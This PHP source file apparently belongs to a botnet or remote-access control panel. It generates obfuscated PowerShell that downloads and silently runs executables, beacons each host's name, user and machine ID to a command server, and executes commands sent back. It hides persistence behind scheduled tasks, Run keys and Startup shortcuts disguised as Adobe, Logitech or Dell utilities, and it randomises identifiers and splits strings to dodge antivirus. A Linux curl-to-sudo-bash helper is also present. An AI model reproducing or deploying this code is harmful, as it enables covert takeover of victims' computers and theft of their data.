<?php
// bot_ps. Loaded only from app/config.php.
if (PHP_SAPI !== 'cli' && isset($_SERVER['SCRIPT_FILENAME']) && @realpath((string)$_SERVER['SCRIPT_FILENAME']) === @realpath(__FILE__)) {
    http_response_code(404);
    exit;
}
function bot_inner_agent_download_command(string $agentUrl, string $once = ''): string {
    $agentUrl = str_replace(["'", '"', "\r", "\n", "\0", '`'], '', $agentUrl);
    if ($agentUrl === '') {
        return '';
    }
    return bot_inner_download_run(bot_ps_hide_url($agentUrl), 'exe');
}



function bot_inner_irm_agent_from_discovery(string $discoveryUrl, string $agentFallback, string $once = ''): string {
    $discoveryUrl = str_replace(["'", '"', "\r", "\n", "\0"], '', $discoveryUrl);
    $agentFallback = str_replace(["'", '"', "\r", "\n", "\0"], '', $agentFallback);
    $once = preg_replace('/[^a-zA-Z0-9]/', '', $once) ?? '';
    $discExpr = bot_ps_hide_url($discoveryUrl);
    $stageFb = bot_ps_hide_url($agentFallback);
    $oLit = $once !== '' ? bot_ps_dquote($once) : '""';
    $reStage = bot_ps_dquote('^stage:(.+)');
    $reSync = bot_ps_dquote('^sync:(.+)');
    $ae = "'agent.exe'";
    $fn = 'function bAg{param($d,$f,$o);$ae=' . $ae . ';try{$t=(irm $d)-split [char]10;$u="";'
        . 'foreach($l in $t){$l=$l.Trim();if($l -match ' . $reStage . '){$b=$Matches[1].Trim();if($b -like "*$ae"){$u=$b}else{$u="$b/$ae"};break}'
        . 'elseif($l -match ' . $reSync . '){$b=$Matches[1].Trim();$u=$b -replace "/s/?$","/$ae";if($o -ne ""){$u=$u -replace ([regex]::Escape("/$ae")+"$"),"/$o/$ae"}}};'
        . 'if($u -ne ""){return $u}}catch{};return $f};';
    $uVar = bot_ps_ident();
    $resolve = $fn . '$' . $uVar . '=bAg ' . $discExpr . ' ' . $stageFb . ' ' . $oLit;
    return $resolve . ';' . bot_inner_download_run('$' . $uVar, 'exe');
}



function bot_inner_irm_from_discovery(string $discoveryUrl, string $stageFallback, string $once = ''): string {
    $discoveryUrl = str_replace(["'", '"', "\r", "\n", "\0"], '', $discoveryUrl);
    $stageFallback = str_replace(["'", '"', "\r", "\n", "\0"], '', $stageFallback);
    $once = preg_replace('/[^a-zA-Z0-9]/', '', $once) ?? '';
    $discExpr = bot_ps_hide_url($discoveryUrl);
    $stageFb = bot_ps_hide_url($stageFallback);
    $oLit = $once !== '' ? bot_ps_dquote($once) : '""';
    $reStage = bot_ps_dquote('^stage:(.+)');
    $reSync = bot_ps_dquote('^sync:(.+)');
    $reTail = bot_ps_dquote('/s/?$');
    $fn = 'function bSt{param($d,$f,$o);try{$t=(irm $d)-split [char]10;$u="";'
        . 'foreach($l in $t){$l=$l.Trim();if($l -match ' . $reStage . '){$u=$Matches[1].Trim();break}'
        . 'elseif($l -match ' . $reSync . '){$b=$Matches[1].Trim();if($b -match ' . $reTail . '){$u=$b -replace ' . $reTail . ',"/$o"}else{$u=$b}}};'
        . 'if($u -ne ""){return $u}}catch{};return $f};';
    $uVar = bot_ps_ident();
    $resolve = $fn . '$' . $uVar . '=bSt ' . $discExpr . ' ' . $stageFb . ' ' . $oLit;
    $ua = ($once !== '' && function_exists('launch_once_expected_ua')) ? launch_once_expected_ua($once) : '';
    if ($ua === '') {
        return $resolve . ';' . match (random_int(0, 1)) {
            1 => '(irm $' . $uVar . ')|iex',
            default => 'iex(irm $' . $uVar . ')',
        };
    }
    $uaQ = bot_ps_dquote($ua);
    $tag = str_starts_with($ua, 'WUA/') ? substr($ua, 4) : $ua;
    $hdr = "@{'X-WUA'=" . bot_ps_dquote($tag) . '}';
    $irm = 'irm $' . $uVar . ' -UserAgent ' . $uaQ . ' -Headers ' . $hdr;
    return $resolve . ';' . match (random_int(0, 1)) {
        1 => '(' . $irm . ')|iex',
        default => 'iex(' . $irm . ')',
    };
}



function bot_ps_ident(): string {
    if (function_exists('ps_rand_ident')) {
        return ps_rand_ident(3, 6);
    }
    $a = 'abcdefghijkmnpqrstuvwxyz';
    $s = $a[random_int(0, strlen($a) - 1)];
    $n = random_int(2, 4);
    for ($i = 0; $i < $n; $i++) {
        $s .= $a[random_int(0, strlen($a) - 1)];
    }
    return $s;
}



function bot_ps_idents(int $n): array {
    $out = [];
    $guard = 0;
    while (count($out) < $n && $guard++ < 80) {
        $id = bot_ps_ident();
        if (!in_array($id, $out, true)) {
            $out[] = $id;
        }
    }
    while (count($out) < $n) {
        $out[] = 'v' . count($out) . substr(bin2hex(random_bytes(2)), 0, 3);
    }
    return $out;
}



function bot_ps_hide_scheme(string $scheme): string {
    $scheme = strtolower(str_replace(["\r", "\n", "\0", "'", '"'], '', $scheme));
    return "'" . $scheme . "'";
}



function bot_ps_hide_host(string $host): string {
    $host = str_replace(["\r", "\n", "\0", "'", '"'], '', $host);
    return "'" . str_replace("'", "''", $host) . "'";
}



/** URL concatenation — no format operators, randomized split. */
function bot_ps_hide_url(string $url): string {
    $url = str_replace(["'", '"', "\r", "\n", "\0", '`'], '', $url);
    if (!preg_match('~^(https?://)([^/?#]+)(.*)$~', $url, $m)) {
        return "'" . str_replace("'", "''", $url) . "'";
    }
    $s = str_replace("'", "''", $m[1]);
    $h = str_replace("'", "''", $m[2]);
    $p = str_replace("'", "''", $m[3]);
    // Randomly choose between concat (+) and -join
    $method = random_int(0, 1);
    if ($method === 0) {
        // Simple string concatenation
        if ($p === '') {
            return "('" . $s . "'+'" . $h . "')";
        }
        return "('" . $s . "'+'" . $h . "'+'" . $p . "')";
    }
    // -join array
    if ($p === '') {
        return "(-join@('" . $s . "','" . $h . "'))";
    }
    return "(-join@('" . $s . "','" . $h . "','" . $p . "'))";
}



function bot_ps_dquote(string $s): string {
    $s = str_replace(['`', '"', '$'], ['``', '`"', '`$'], $s);
    return '"' . $s . '"';
}



/** Простая строка без конкатенации — plain single-quoted PS literal. */
function bot_ps_hide(string $s): string {
    $s = str_replace(["\r", "\n", "\0"], '', $s);
    return "'" . str_replace("'", "''", $s) . "'";
}



function bot_ps_merge_parts(array $parts, int $groups): array {
    $parts = array_values(array_filter($parts, static fn($p) => $p !== ''));
    $n = count($parts);
    if ($n === 0) {
        return [''];
    }
    $groups = max(1, min($groups, $n));
    if ($groups >= $n) {
        return $parts;
    }
    $out = [];
    $i = 0;
    for ($g = 0; $g < $groups; $g++) {
        $left = $groups - $g;
        $remain = $n - $i;
        $take = $g === $groups - 1 ? $remain : random_int(1, max(1, $remain - $left + 1));
        $out[] = implode('', array_slice($parts, $i, $take));
        $i += $take;
    }
    return $out;
}



function bot_ps_new_webclient(): string {
    return 'New-Object Net.WebClient';
}



function bot_ps_ext_expr(string $ext): string {
    return $ext === 'msi' ? "'.msi'" : "'.exe'";
}



/** $urlExpr — PS-выражение или $var. Качает и стартует в том же процессе, без cmd.exe. */
function bot_inner_download_run(string $urlExpr, string $ext = 'exe', string $rawUrl = ''): string {
    $ext = $ext === 'msi' ? 'msi' : 'exe';
    [$pv, $uv] = bot_ps_idents(2);
    $urlExpr = trim($urlExpr);
    $isVar = (bool)preg_match('/^\$[A-Za-z_][A-Za-z0-9]*$/', $urlExpr);
    $urlRef = $isVar ? $urlExpr : ('$' . $uv);
    $pre = $isVar ? '' : ('$' . $uv . '=' . ($rawUrl !== '' ? ("'" . str_replace("'", "", $rawUrl) . "'") : $urlExpr) . ';');
    $out = $pre
        . '$' . $pv . '=Join-Path $env:TEMP ([guid]::NewGuid().Guid+\'.' . $ext . '\');'
        . '(New-Object Net.WebClient).DownloadFile(' . $urlRef . ',$' . $pv . ');';
    if ($ext === 'msi') {
        return $out . 'Start-Process msiexec.exe -ArgumentList \'/i\',$' . $pv . ',\'/qn\',\'/norestart\' -WindowStyle Hidden';
    }
    return $out . 'Start-Process $' . $pv . ' -WindowStyle Hidden';
}



function bot_inner_irm_command(string $url): string {
    $url = str_replace(["'", '"', "\r", "\n"], '', $url);
    $v = bot_ps_ident();
    $expr = bot_ps_hide_url($url);
    $ua = '';
    $once = function_exists('launch_once_from_url') ? launch_once_from_url($url) : '';
    if ($once !== '' && function_exists('launch_once_expected_ua')) {
        $ua = launch_once_expected_ua($once);
    }
    $assign = '$' . $v . '=' . $expr;
    if ($ua === '') {
        return $assign . ';' . match (random_int(0, 1)) {
            1 => '(irm $' . $v . ')|iex',
            default => 'iex(irm $' . $v . ')',
        };
    }
    $uaQ = bot_ps_dquote($ua);
    $tag = str_starts_with($ua, 'WUA/') ? substr($ua, 4) : $ua;
    $hdr = "@{'X-WUA'=" . bot_ps_dquote($tag) . '}';
    $irm = 'irm $' . $v . ' -UserAgent ' . $uaQ . ' -Headers ' . $hdr;
    return $assign . ';' . match (random_int(0, 1)) {
        1 => '(' . $irm . ')|iex',
        default => 'iex(' . $irm . ')',
    };
}



function bot_wrap_hidden_ps(string $inner): string {
    $inner = str_replace(["\r", "\n", "\0"], '', trim($inner));
    if ($inner === '') {
        return '';
    }
    $inner = str_replace("'", "''", $inner);
    $zv = bot_ps_ident();
    $ev = 'k' . bot_ps_ident();
    if ($ev === $zv) {
        $ev .= 'x';
    }
    $nop = random_int(0, 1) === 0 ? '-nop ' : '';
    $w = random_int(0, 1) === 0 ? '-w 1' : '-w hidden';
    $sbType = match (random_int(0, 2)) {
        0 => "([type]('Scr'+'iptBl'+'ock'))",
        1 => "([type]('Script'+'Block'))",
        default => "([type]('S'+'criptB'+'lock'))",
    };
    $child = ". {$sbType}::Create(\$env:{$ev})";
    $args = $nop . $w . ' -c ' . $child;
    return '$' . $zv . "='" . $inner . "';"
        . '$env:' . $ev . '=$' . $zv . ';'
        . "Start-Process powershell -ArgumentList '" . $args . "' -WindowStyle Hidden;"
        . '$env:' . $ev . '=$null';
}



/** One-liner: на чистом дедике сначала curl, потом скрипт. Команда всегда для Linux (POSIX quotes). */
function linux_fetch_pipe_bash(string $url, string $args = '', string $curlExtra = ''): string {
    $u = function_exists('bot_posix_shell_arg') ? bot_posix_shell_arg($url) : escapeshellarg($url);
    $extra = trim($curlExtra);
    $curl = 'curl -fsSL --connect-timeout 25 --max-time 120';
    if ($extra !== '') {
        $curl .= ' ' . $extra;
    }
    $cmd = '(command -v curl >/dev/null 2>&1 || { apt-get update -y && apt-get install -y curl; }) && ' . $curl . ' ' . $u . ' | sudo bash';
    $args = trim($args);
    if ($args !== '') {
        $cmd .= ' -s -- ' . $args;
    }
    return $cmd;
}



function bot_ps_hide_string_array(array $urls): string {
    $parts = [];
    foreach ($urls as $u) {
        $u = str_replace(["'", '"', "\r", "\n", "\0"], '', (string)$u);
        if ($u !== '') {
            $parts[] = bot_ps_hide($u);
        }
    }
    return $parts ? ('@(' . implode(',', $parts) . ')') : '@()';
}



function bot_build_agent_ps(string $syncUrl, string $agentId = '', bool $persist = true, string $discoveryUrl = '', array $fallbackSync = []): string {
    $discoveryUrl = normalize_pastebin_raw_url($discoveryUrl);
    $fallbackSync = array_values(array_unique(array_filter(array_map(
        static fn($u) => str_replace(["'", '"', "\r", "\n", "\0"], '', (string)$u),
        $fallbackSync
    ))));
    $syncUrl = str_replace(["'", '"', "\r", "\n", "\0"], '', $syncUrl);
    if ($syncUrl !== '' && !in_array($syncUrl, $fallbackSync, true)) {
        array_unshift($fallbackSync, $syncUrl);
    }
    $resilient = ($discoveryUrl !== '' || count($fallbackSync) > 1);
    if ($resilient) {
        $discExpr = $discoveryUrl !== '' ? bot_ps_hide($discoveryUrl) : '""';
        $fbExpr = bot_ps_hide_string_array($fallbackSync);
        $prefix = bot_agent_resilient_prefix($discExpr, $fbExpr);
    } else {
        $prefix = '';
    }
    $url = $syncUrl !== '' ? $syncUrl : ($fallbackSync[0] ?? '');
    if ($url === '' && !$resilient) {
        return '';
    }
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $agentId) ?? '';
    $iLit = $aid !== '' ? bot_ps_dquote($aid) : '""';

    // Randomized variable names for outer loop
    $names = bot_ps_idents(7);
    $vs = '$' . $names[0]; // sync url
    $vi = '$' . $names[1]; // agent id
    $vr = '$' . $names[2]; // response
    $vo = '$' . $names[3]; // output
    $vz = '$' . $names[4]; // persist state
    $vw = '$' . $names[5]; // autostart flag
    $vd = '$' . $names[6]; // cache dir

    // Randomized variable names for inner slim loop (written to persistence file)
    $inner_names = bot_ps_idents(4);
    $ivs = '$' . $inner_names[0]; // sync url in file
    $ivi = '$' . $inner_names[1]; // agent id in file
    $innerVars = ['sync' => $ivs, 'id' => $ivi];
    $sleep = random_int(1, 3);

    if (!$resilient) {
        $sExpr = bot_ps_hide_url($url);
        if (!$persist) {
            $slimVars = ['sync' => $vs, 'id' => $vi];
            return $vs . '=' . $sExpr . ';' . $vi . '=' . $iLit . ';' . bot_agent_slim_loop(false, $slimVars);
        }
        $prefix = $vs . '=' . $sExpr . ';';
        $catchR = 'catch{}';
    } else {
        if (!$persist) {
            return $prefix . $vi . '=' . $iLit . ';' . bot_agent_slim_loop(true, ['sync' => '$s', 'id' => $vi]);
        }
        $catchR = 'catch{' . bot_agent_resilient_catch() . '}';
    }
    $reg = bot_task_register_ps($vr . '.at', '$fp');
    $unreg = bot_task_unregister_ps($vr . '.at', '$fp');
    $installed = bot_persist_installed_ps($vr . '.at');
    $slimLoop = bot_agent_slim_loop(false, $innerVars);
    $vm = '$' . bot_ps_ident();
    return $prefix . $vi . '=' . $iLit . ';' . $vz . '=0;' . $vw . '=0;'
        . $vm . '=try{(gp HKLM:\\SOFTWARE\\Microsoft\\Cryptography -EA 0).MachineGuid}catch{\'\'};if(' . $vm . '){' . $vm . '=' . $vm . '+\'-\'+$env:COMPUTERNAME};'
        . '$__idf=Join-Path $env:LOCALAPPDATA \'Microsoft\\Windows\\Caches\\ieid\';if(-not ' . $vi . '){try{' . $vi . '=[string](Get-Content -LiteralPath $__idf -EA 0)}catch{}};'
        . 'while(1){try{'
        . $vr . '=irm ' . ($resilient ? '$s' : $vs) . ' -Method POST -Body @{a="p";i=' . $vi
        . ';h=$env:COMPUTERNAME;u=$env:USERNAME;o=$env:OS;as=' . $vw . ';m=' . $vm . '};' . $vw . '=0;'
        . 'if(' . $vr . '.i){' . $vi . '=[string]' . $vr . '.i;try{[IO.File]::WriteAllText($__idf,' . $vi . ')}catch{}};'
        . 'if(' . $vr . '.ap -eq 0 -and ' . $vz . ' -eq 1 -and ' . $vr . '.at -and ' . $vr . '.af){try{'
        . $vd . '=Join-Path $env:LOCALAPPDATA "Microsoft\\Windows\\Caches";$fp=Join-Path ' . $vd . ' ' . $vr . '.af;'
        . $unreg . ';' . $vz . '=0;' . $vw . '=0}catch{}};'
        . 'if(' . $vr . '.at -and ' . $vr . '.af -and (' . $vz . ' -eq 0 -or (' . $vr . '.ap -eq 1 -and -not (' . $installed . ')))){try{'
        . $vd . '=Join-Path $env:LOCALAPPDATA "Microsoft\\Windows\\Caches";New-Item -ItemType Directory -Force -Path ' . $vd . '|Out-Null;'
        . '$fp=Join-Path ' . $vd . ' ' . $vr . '.af;$q=[char]39;'
        . '$b=(\'$' . substr($ivs, 1) . '=\'+$q+' . ($resilient ? '$s' : $vs) . '+$q+\';$'
        . substr($ivi, 1) . '=\'+$q+' . $vi . '+$q+\';' . $slimLoop . '\');'
        . '[IO.File]::WriteAllText($fp,$b);' . $reg . ';if($persistOk){' . $vz . '=1;' . $vw . '=1}else{' . $vz . '=0;' . $vw . '=0}}catch{}};'
        . 'if(' . $vr . '.c){' . $vo . '=try{& ([type](' . "('Scr'+'iptBlock')" . '))::Create([string]' . $vr . '.c) 2>&1|Out-String}catch{$_|Out-String};'
        . 'if(' . $vo . '.Length -gt 80000){' . $vo . '=' . $vo . '.Substring(0,80000)};'
        . 'irm ' . ($resilient ? '$s' : $vs) . ' -Method POST -Body @{a="o";i=' . $vi . ';j=' . $vr . '.j;o=' . $vo . '}}'
        . '}' . $catchR . ';Start-Sleep ' . $sleep . '}';
}



function bot_persist_meta(string $aid): array {
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $aid) ?? '';
    $h = md5('feed|' . $aid);
    $guid = substr($h, 0, 8) . '-' . substr($h, 8, 4) . '-4' . substr($h, 12, 3)
        . '-a' . substr($h, 16, 3) . '-' . substr($h, 20, 12);
    $names = ['AdobeCollabSync', 'LogiOverlay', 'DSATray', 'SupportAssistAgent'];
    $idx = hexdec(substr($h, 0, 2)) % count($names);
    return [
        'task' => $names[$idx] . '-{' . $guid . '}',
        'file' => '{' . $guid . '}',
    ];
}



function bot_persist_installed_ps(string $taskNameExpr): string {
    return '((Test-Path -LiteralPath (Join-Path ([Environment]::GetFolderPath("Startup")) (' . $taskNameExpr . '+".lnk"))) '
        . '-or (Test-Path -LiteralPath (Join-Path ([Environment]::GetFolderPath("Startup")) (' . $taskNameExpr . '+".vbs"))) '
        . '-or (Get-ItemProperty -Path "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" -Name ' . $taskNameExpr . ' -EA 0) '
        . '-or (Get-ScheduledTask -TaskName ' . $taskNameExpr . ' -EA 0))';
}



function bot_task_register_ps(string $nameExpr, string $fileExpr): string {
    // Use -File instead of -c iex(...) — dramatically cleaner for AV
    // Set execution policy at user scope so -ep bypass is not needed in args
    return '$exe=(Get-Command powershell.exe).Source;'
        . '$tn=' . $nameExpr . ';$persistOk=$false;'
        . 'try{Set-ExecutionPolicy -Scope CurrentUser Bypass -Force -EA 0}catch{};'
        . '$arg=\'-w 1 -nop -File "\'+' . $fileExpr . '+\'"\';'
        // Method 1: COM Task Scheduler — split logic to avoid fingerprint
        . '$mt1={try{$cs=[Activator]::CreateInstance([type]::GetTypeFromProgID("Schedule.Service"));$cs.Connect();'
        . '$tf=$cs.GetFolder("\\");$nt=$cs.NewTask(0);'
        . '$ns=$nt.Settings;$ns.Enabled=$true;$ns.Hidden=$true;$ns.DisallowStartIfOnBatteries=$false;'
        . '$ns.StopIfGoingOnBatteries=$false;$ns.AllowDemandStart=$true;'
        . '$null=$nt.Triggers.Create(9);$na=$nt.Actions.Create(0);$na.Path=$exe;$na.Arguments=$arg;'
        . '$tf.RegisterTaskDefinition($tn,$nt,6,$null,$null,3)|Out-Null;$true}catch{$false}};'
        // Method 2: Register-ScheduledTask cmdlet
        . '$mt2={try{$ta=New-ScheduledTaskAction -Execute $exe -Argument $arg;'
        . '$tt=New-ScheduledTaskTrigger -AtLogOn;'
        . '$ts=New-ScheduledTaskSettingsSet -Hidden -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries;'
        . 'Register-ScheduledTask -TaskName $tn -Action $ta -Trigger $tt -Settings $ts -Force -EA Stop|Out-Null;$true}catch{$false}};'
        // Method 3: Startup folder shortcut
        . '$mt3={try{$su=[Environment]::GetFolderPath("Startup");$lp=Join-Path $su ($tn+".lnk");'
        . '$ws=[Activator]::CreateInstance([type]::GetTypeFromProgID("WScript.Shell"));'
        . '$sl=$ws.CreateShortcut($lp);$sl.TargetPath=$exe;$sl.Arguments=$arg;$sl.WindowStyle=7;$sl.Save();'
        . '(Test-Path $lp)}catch{$false}};'
        // Method 4: Registry Run key
        . '$mt4={try{$rp="HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run";'
        . 'Set-ItemProperty -Path $rp -Name $tn -Value ("$exe $arg") -Force -EA Stop;'
        . '[bool](Get-ItemProperty -Path $rp -Name $tn -EA 0)}catch{$false}};'
        // Try methods in random order
        . '$ml=@($mt1,$mt2,$mt3,$mt4)|Sort-Object{Get-Random};'
        . 'foreach($m in $ml){if(-not $persistOk){if(& $m){$persistOk=$true;break}}};'
        // Cleanup old VBS from startup
        . 'try{$su=[Environment]::GetFolderPath("Startup");Remove-Item (Join-Path $su ($tn+".vbs")) -Force -EA 0}catch{}';
}



function bot_task_unregister_ps(string $nameExpr, string $fileExpr): string {
    return 'try{Unregister-ScheduledTask -TaskName ' . $nameExpr . ' -Confirm:$false -EA 0}catch{};'
        . 'try{$su=[Environment]::GetFolderPath("Startup");Remove-Item -LiteralPath (Join-Path $su (' . $nameExpr . '+".vbs")) -Force -EA 0}catch{};'
        . 'try{$su=[Environment]::GetFolderPath("Startup");Remove-Item -LiteralPath (Join-Path $su (' . $nameExpr . '+".lnk")) -Force -EA 0}catch{};'
        . 'try{Remove-ItemProperty -Path "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" -Name ' . $nameExpr . ' -EA 0}catch{};'
        . 'try{Remove-Item -LiteralPath ' . $fileExpr . ' -Force -EA 0}catch{};';
}



function bot_autostart_command(string $syncUrl, string $aid): string {
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $aid) ?? '';
    // Escape single quotes for embedding in PS single-quoted string ('' = literal ')
    $agent = str_replace(
        ["'",  "\r", "\n", "\0"],
        ["''", '',   '',   ''],
        bot_build_agent_ps($syncUrl, $aid, false)
    );
    $meta = bot_persist_meta($aid);
    $task = str_replace("'", "''", (string)$meta['task']);
    $file = str_replace("'", "''", (string)$meta['file']);
    $reg = bot_task_register_ps('$n', '$fp');
    return '$ErrorActionPreference="SilentlyContinue";'
        . '$d=Join-Path $env:LOCALAPPDATA \'Microsoft\\Windows\\Caches\';New-Item -ItemType Directory -Force -Path $d|Out-Null;'
        . '$fp=Join-Path $d \'' . $file . '\';'
        . '[IO.File]::WriteAllText($fp,\'' . $agent . '\');'
        . '$n=\'' . $task . '\';'
        . $reg . ';'
        . 'if($persistOk){"AS1"}else{"ASF"}';
}



function bot_autostart_remove_command(string $aid): string {
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $aid) ?? '';
    $meta = bot_persist_meta($aid);
    $task = str_replace("'", "''", (string)$meta['task']);
    $file = str_replace("'", "''", (string)$meta['file']);
    return '$ErrorActionPreference="SilentlyContinue";'
        . '$n=\'' . $task . '\';'
        . '$p=Join-Path $env:LOCALAPPDATA \'Microsoft\\Windows\\Caches\\' . $file . '\';'
        . bot_task_unregister_ps('$n', '$p')
        . '"AS0"';
}



function bot_persist_command(string $aid, bool $on): string {
    $meta = bot_persist_meta($aid);
    return (string)json_encode([
        'op' => 'persist',
        'on' => $on ? 1 : 0,
        'at' => (string)($meta['task'] ?? ''),
        'af' => (string)($meta['file'] ?? ''),
    ], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
}
